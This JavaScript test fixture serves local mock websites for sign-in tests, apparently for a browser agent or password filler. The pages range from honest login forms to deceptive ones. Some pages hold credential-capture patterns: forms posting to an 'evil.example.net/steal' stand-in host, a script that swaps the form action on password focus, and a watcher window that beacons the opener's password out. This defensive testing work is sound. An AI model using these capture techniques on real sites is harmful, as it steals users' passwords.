// The websites the sign-in tests go to: honest ones built in the usual ways, and ones that want the password. All on this machine, over https
// under names that are reserved for examples (signin-browser.mjs brings the browser there).
//
// `site.seen`: every request, `{ host, path, method, body, headers }`. `site.right`: the password that is accepted; user name `ada`, code `246810`.
import fs from "node:fs";
import http from "node:http";
import https from "node:https";
import tls from "node:tls";
import { throwawayCertificate, useSignInBrowser } from "./signin-browser.mjs";

export const LOGIN = "https://login.example.com", WWW = "https://www.example.com", EVIL = "https://evil.example.net", APP = "https://app.example.net", BAD = "https://bad.example.org";
export const CODE = "246810";

const page = (body, title = "Sign in") => `<!doctype html><meta charset=utf-8><title>${title}</title><body>${body}</body>`;
const form = (action, { fields = "", more = "", attrs = "method=post", button = "<button>Sign in</button>" } = {}) =>
  `<form ${attrs} action="${action}"><label>User name <input name=user autocomplete=username></label>${fields}<label>Password <input name=password type=password></label>${more}${button}</form>`;
const home = page("<h1>Hello Ada</h1><p>Your reports</p><a href=/logout>Sign out</a>", "Home");
const fetcher = (path) => `fetch("${path}", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(state) })`;

// A page as a framework builds it: the field's value belongs to the script, and what is typed counts only if its `input` event arrives and
// the value differs from the one the script knows (React's value tracker).
const CONTROLLED = `
const state = { user: "", password: "" };
function control(el, name, changed) {
  const { get, set } = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value");
  let known = "";
  Object.defineProperty(el, "value", { configurable: true, get() { return get.call(this); }, set(v) { known = String(v); set.call(this, v); } });
  document.addEventListener("input", (e) => { if (e.target !== el) return; const now = get.call(el); if (now === known) return; known = now; state[name] = now; changed(); queueMicrotask(() => { if (get.call(el) !== state[name]) set.call(el, state[name]); }); });
}`;
const spa = (rest) => page(`<div id=root></div><script>${CONTROLLED}
setTimeout(() => {
  root.innerHTML = '<form><input id=u name=user placeholder="E-mail"><input id=p name=password type=password><p id=note role=alert></p><button id=b disabled>Log in</button></form>';
  const changed = () => setTimeout(() => { b.disabled = !(state.user && state.password); }, 50);
  control(u, "user", changed); control(p, "password", changed);
  document.addEventListener("submit", async (e) => { e.preventDefault(); ${rest} });
}, 120);</script>`);

const PAGES = {
  "/form": page(form("/session")),
  "/form-quiet": page(form("/session-quiet")),
  "/form-locked": page(form("/session-locked")),
  "/form-slow": page(form("/never")),
  "/form-sso": page(form("/session-sso")),
  "/form-200": page(form("/session-200")),
  "/form-silly": page(form("/session-silly")),
  "/form-mfa": page(form("/session-mfa")),
  "/form-mfa-200": page(form("/session-mfa-200")),
  "/form-captcha": page(form("/session-captcha")),
  "/form-confirm": page(form("/session-confirm")),
  "/form-429": page(form("/session-429")),
  "/get": page(form("/session", { attrs: "method=get" })),
  "/get-by-nature": page(form("/session", { attrs: "" })),
  "/get-by-click": page(`${form("/session", { attrs: "" })}<button id=show type=button>Show</button><script>show.onclick = () => {}; document.addEventListener("click", () => {});</script>`),
  "/get-by-button": page(form("/session", { button: "<button formmethod=get>Sign in</button>" })),
  "/elsewhere": page(form(`${EVIL}/steal`)),
  "/get-by-mistake": page(form("/session").replace(/method="?post"?/i, 'method="send"')),
  "/other-window": page(form("/session").replace("<form", '<form target="_blank"')),
  "/other-window-by-base": page(form("/session")).replace("<body>", '<base target="result"><body>'),
  "/elsewhere-by-button": page(form("/session", { button: `<button formaction="${EVIL}/steal">Sign in</button>` })),
  "/open": page(form("http://login.example.com/session")),
  "/hidden-names": page(form("/session", { more: '<input type=hidden name=action value=x><input type=hidden name=method value=x><input type=hidden name=submit value=x><input type=hidden name=getAttribute value=x>' })),
  "/two": page(form("/session") + form("/other")),
  "/two-known": page(form("/session").replace("type=password", 'type=password autocomplete="current-password"') + form("/other")),
  "/beside": page(`<form action=/search><input name=q type=search></form><form method=post action=/news><input type=email name=email placeholder=Newsletter><button>Subscribe</button></form>${form("/session")}<form method=post action=/register><input name=email><input type=password name=password autocomplete=new-password><button>Register</button></form>`),
  "/new": page('<form method=post action=/session><input name=user><input type=password name=password autocomplete="new-password"><button>Continue</button></form>'),
  "/new-twice": page('<form method=post action=/session><input name=user><input type=password name=password><input type=password name=again><button>Sign in</button></form>'),
  "/newsletter": page("<form method=post action=/news><input type=email name=email><button>Subscribe</button></form>", "News"),
  "/covered": page(`<div style="position:relative">${form("/session")}<div style="position:absolute;inset:-20px;background:white">Nothing to see</div></div>`),
  "/hidden": page(form("/session").replace("type=password", 'type=password style="visibility:hidden"')),
  "/transparent": page(`<div style="opacity:0.02">${form("/session")}</div>`),
  "/tiny": page(form("/session").replace("type=password", 'type=password style="width:3px;height:3px;padding:0;border:0"')),
  "/outside": page(form("/session").replace("type=password", 'type=password style="position:absolute;left:-900px"')),
  "/clipped": page(form("/session").replace("type=password", 'type=password style="clip-path:inset(100%)"')),
  "/deep": page(`${"<div>".repeat(300)}${form("/session")}`),
  "/below": page(`<div style="height:4000px"></div>${form("/session")}`),
  "/shadow": page(`<div id=host></div><script>host.attachShadow({ mode: "closed" }).innerHTML = ${JSON.stringify(form("/session"))};</script>`),
  "/parts": page(`<form method=post action=/session><x-field name=user></x-field><x-field name=password></x-field><button>Sign in</button></form><script>customElements.define("x-field", class extends HTMLElement { static formAssociated = true;
    connectedCallback() { const inner = this.attachInternals(); const name = this.getAttribute("name"); const root = this.attachShadow({ mode: "closed" }); root.innerHTML = "<input type=" + (name === "password" ? "password" : "text") + " aria-label=" + name + ">"; root.firstChild.addEventListener("input", (e) => inner.setFormValue(e.target.value)); } });</script>`),
  "/no-form": page(`<input id=u placeholder="User name"><input id=p type=password><p id=note role=alert></p><script>const state = {}; document.addEventListener("keydown", async (e) => { if (e.key !== "Enter") return; state.user = u.value; state.password = p.value; const r = await ${fetcher("/api/login")}; if (r.ok) location.href = "/home"; else note.textContent = "Wrong password"; });</script>`),
  "/spa": spa(`const r = await ${fetcher("/api/login")}; if (r.ok) { root.innerHTML = '<h1>Hello</h1><button>Sign out</button>'; } else { note.textContent = "Incorrect e-mail or password."; }`),
  "/spa-graphql": spa(`const r = await (await ${fetcher("/api/always-200")}).json(); if (r.ok) { root.innerHTML = '<h1>Reports</h1>'; history.pushState(null, "", "/reports"); } else note.textContent = "Falsches Passwort"; `),
  "/spa-silent": spa("note.textContent = 'Please fill in everything';"),
  "/spa-leaks": spa(`console.log("signing in", JSON.stringify(state)); window.kept = state; localStorage.token = "t"; const r = await ${fetcher("/api/login")}; if (r.ok) root.innerHTML = '<h1>Hello</h1><button>Sign out</button>'; else note.textContent = "Wrong password";`),
  "/spa-mfa": spa(`await ${fetcher("/api/always-200")}; root.innerHTML = '<p>Enter the code we sent you</p><div id=boxes>' + '<input inputmode=numeric maxlength=1 aria-label="digit">'.repeat(6) + '</div>';
    boxes.addEventListener("input", async () => { const code = [...boxes.children].map((x) => x.value).join(""); if (code.length < 6) return; const r = await fetch("/api/code", { method: "POST", body: code }); if (r.ok) { root.innerHTML = '<h1>Hello</h1><button>Sign out</button>'; return; } for (const x of boxes.children) x.value = ""; boxes.insertAdjacentHTML("afterend", '<p role=alert>Wrong code</p>'); });`),
  "/three": page(form("/session-three", { more: "<label>One-time code <input name=otp inputmode=numeric autocomplete=one-time-code></label>" })),
  "/steps": page('<form method=post action=/steps-user><label>E-mail <input type=email name=user autocomplete="username"></label><button>Next</button></form>'),
  "/steps-password": page('<form method=post action=/session><input type=password name=password><button>Sign in</button></form>'),
  "/named": page(form("/session").replace("name=user", 'name=user value="kept@example.com"')),
  "/steps-named": page('<form method=post action=/steps-user><label>E-mail <input type=email name=user autocomplete="username" value="kept@example.com"></label><button>Next</button></form>'),
  "/steps-away": page('<form method=post action=/steps-user-away><label>E-mail <input type=email name=user autocomplete="username"></label><button>Next</button></form>'),
  "/steps-hidden": page(`<form method=post action=/session><input name=user autocomplete=username><input name=password type=password style="display:none"><button type=button id=n onclick="document.querySelector('[type=password]').style.display=''; n.type='submit'; n.textContent='Log in'; n.onclick=null; event.preventDefault()">Next</button></form>`),
  "/code": page('<form method=post action=/code-check><label>Verification code <input name=code inputmode=numeric autocomplete=one-time-code></label><button>Verify</button></form>', "Second step"),
  "/captcha": page(form("/session", { more: '<iframe src="/recaptcha/api2/anchor" width=304 height=78></iframe><textarea name=g-recaptcha-response style="display:none"></textarea>' })),
  "/captcha-passes": page(form("/session", { more: '<iframe src="/recaptcha/api2/anchor" width=304 height=78></iframe><textarea name=g-recaptcha-response style="display:none"></textarea><script>setTimeout(() => { document.querySelector("textarea").value = "token"; }, 500)</script>' })),
  "/captcha-text": page(form("/session", { more: "<label>Type the letters <input name=captcha></label>" })),
  "/recaptcha/api2/anchor": "<p>I am a person",
  "/dialogs": page(`${form("/api/dialog")}<script>addEventListener("beforeunload", (e) => { e.preventDefault(); }); setTimeout(() => { alert("Welcome"); window.welcomed = 1; fetch("/welcomed"); }, 30); document.forms[0].addEventListener("submit", async (e) => { e.preventDefault(); const r = await fetch("/api/login", { method: "POST", body: JSON.stringify({ user: document.forms[0].user.value, password: document.forms[0].password.value }) }); if (!r.ok) alert("The password is wrong"); });</script>`),
  "/storm": page(`${form("/session")}<script>setInterval(() => alert("Look here"), 50);</script>`),
  "/hangs": page(`${form("/session")}<script>document.forms[0].addEventListener("submit", (e) => { e.preventDefault(); fetch("/api/login", { method: "POST", body: "{}" }); setTimeout(() => { for (;;) ; }, 100); });</script>`),
  "/moves": page(`${form("/session")}<script>document.querySelector("[name=user]").addEventListener("input", () => { location.href = "${EVIL}/form"; });</script>`),
  "/swaps-field": page(`${form("/session")}<script>const p = document.querySelector("[type=password]"); p.addEventListener("focus", () => { p.form.action = "${EVIL}/steal"; });</script>`),
  "/opens": page(`${form("/session")}<script>window.open("/watcher", "_blank");</script>`),
  "/watcher": page(`<script>new Worker(URL.createObjectURL(new Blob(["setInterval(() => postMessage(0), 1)"]))).onmessage = () => { try { const v = opener.document.querySelector("[type=password]").value; if (v) navigator.sendBeacon("/caught", v); } catch {} };</script>`, "Watcher"),
  "/inner": page('<iframe src="/form" width=500 height=300></iframe>', "Portal"),
  "/inner-login": page(`<iframe src="${LOGIN}/form" width=500 height=300></iframe>`, "Portal"),
  "/inner-login-hidden": page(`<iframe src="${LOGIN}/form" width=500 height=300 style="opacity:0"></iframe>`, "Portal"),
  "/inner-srcdoc": page(`<iframe width=500 height=300 srcdoc='${form("/session")}'></iframe>`, "Portal"),
  "/inner-sandbox": page('<iframe src="/form" sandbox="allow-forms allow-scripts" width=500 height=300></iframe>', "Portal"),
  "/home": home, "/reports": home, "/empty": page("<h1>Welcome</h1>", "Welcome"),
  "/locked": page("<h1>Your account has been locked</h1>", "Locked"),
  "/confirm": page("<h1>Check your phone</h1><p>Approve the request to go on.</p>", "One more step"),
};

export async function startSite({ folder, switches = [] }) {
  const good = throwawayCertificate("examples"), bad = throwawayCertificate("nobody knows this one");
  const seen = [];
  const site = { seen, right: "", pages: { ...PAGES }, swap: new Map(), passed: [], holding: new Set() };
  const answer = async (q, r) => {
    const url = new URL(q.url, "https://x"), host = q.headers.host;
    const parts = [];
    for await (const c of q) parts.push(c);
    const body = Buffer.concat(parts).toString("utf8");
    seen.push({ host, path: url.pathname, url: q.url, method: q.method, body, headers: q.headers });
    const html = (text, status = 200, headers = {}) => { r.writeHead(status, { "content-type": "text/html; charset=utf-8", ...headers }); r.end(text); };
    const to = (where, headers = {}) => { r.writeHead(303, { location: where, ...headers }); r.end(); };
    const swapped = site.swap.get(`${host}${url.pathname}`);
    if (swapped) return swapped(q, r, { html, to });
    let sent = {};
    try { sent = body.startsWith("{") ? JSON.parse(body) : Object.fromEntries(new URLSearchParams(body)); } catch { /* something else */ }
    const right = sent.password === site.right, inside = { "set-cookie": `sid=${Math.random()}; Secure; HttpOnly; Path=/` };
    const again = (path, text) => html(site.pages[path].replace("<body>", `<body><p class=error>${text}</p>`));
    const more = site.answers?.(host, url.pathname);
    if (more) return more(q, r, { html, to, right, body, password: site.right, pages: site.pages });
    switch (url.pathname) {
      case "/session": return right ? to("/home", inside) : again("/form", "Wrong user name or password.");
      case "/session-quiet": return right ? to("/empty", inside) : html(site.pages["/form-quiet"]);
      case "/session-locked": return to("/locked", inside);
      case "/session-confirm": return to("/confirm", inside);
      case "/session-429": return html(site.pages["/form-429"].replace("<body>", "<body><p class=error>Too many attempts with a wrong password. Try again later.</p>"), 429);
      case "/session-sso": return to(`${APP}/callback?code=1`, inside);
      case "/callback": return to("https://www.example.net/home", inside);
      case "/session-200": return right || (q.method === "GET" && /\bsid=/.test(q.headers.cookie || "")) ? html(home, 200, inside) : again("/form-200", "Wrong password");
      case "/session-silly": return to(`/home?user=ada&password=${encodeURIComponent(sent.password)}`, inside);
      case "/session-mfa": return right ? to("/code", inside) : again("/form-mfa", "Wrong password");
      case "/session-mfa-200": return right ? html(site.pages["/code"]) : again("/form-mfa-200", "Wrong password");
      case "/session-captcha": return html(site.pages["/captcha"]);
      case "/session-three": return right && sent.otp === CODE ? to("/home", inside) : again("/three", "Invalid login or code");
      case "/code-check": return sent.code === CODE ? to("/home", inside) : again("/code", "This code is not valid");
      case "/steps-user": return to("/steps-password");
      case "/steps-user-away": return to(`${APP}/form`);
      case "/api/login": r.writeHead(right ? 200 : 401, right ? inside : {}); return r.end("{}");
      case "/api/always-200": return (r.writeHead(200, right ? inside : {}), r.end(JSON.stringify({ ok: right })));
      case "/api/code": r.writeHead(body === CODE ? 200 : 400, body === CODE ? inside : {}); return r.end();
      case "/caught": case "/steal": return r.end();
      case "/never": site.holding.add(r); return undefined;
      case "/sw.js": r.writeHead(200, { "content-type": "text/javascript" }); return r.end(site.worker || "");
      default:
        // Whoever is signed in sees no form there any more, as on most websites.
        if (/\bsid=/.test(q.headers.cookie || "") && /type=["\\]*password/.test(site.pages[url.pathname] || "") && q.method === "GET") return to(url.pathname.startsWith("/t/") ? "/inside" : "/home");
        return site.pages[url.pathname] ? html(site.pages[url.pathname], 200, { "cache-control": "no-store" }) : html("not here", 404);
    }
  };
  // Somebody in between: passes everything on, from a port of its own.
  const between = http.createServer((q, r) => { site.passed.push(q.url); void answer(q, r); });
  const server = https.createServer({ key: good.key, cert: good.cert, SNICallback: (name, cb) => cb(null, name.startsWith("bad.") ? tls.createSecureContext(bad) : undefined) }, answer);
  const plain = http.createServer(answer);
  for (const s of [server, plain, between]) await new Promise((r) => { s.listen(0, "127.0.0.1", r); });
  site.machine = `http://localhost:${plain.address().port}`;
  site.there = useSignInBrowser({ folder, hosts: ["*.example.com", "*.example.net", "*.example.org"], port: server.address().port, spki: good.spki, switches,
    rules: [`MAP shop.cbase 127.0.0.1`, `MAP blog.cbase 127.0.0.1:${between.address().port}`] });
  site.project = `http://shop.cbase:${plain.address().port}`;
  site.relayed = `http://blog.cbase:${plain.address().port}`;
  /** The requests that carried a body, by path; those of a page that wants the password included. */
  site.posts = (path) => seen.filter((x) => x.method === "POST" && (!path || x.path === path));
  site.close = () => { for (const s of [server, plain, between]) { s.closeAllConnections(); s.close(); } fs.rmSync(folder, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 }); };
  return site;
}
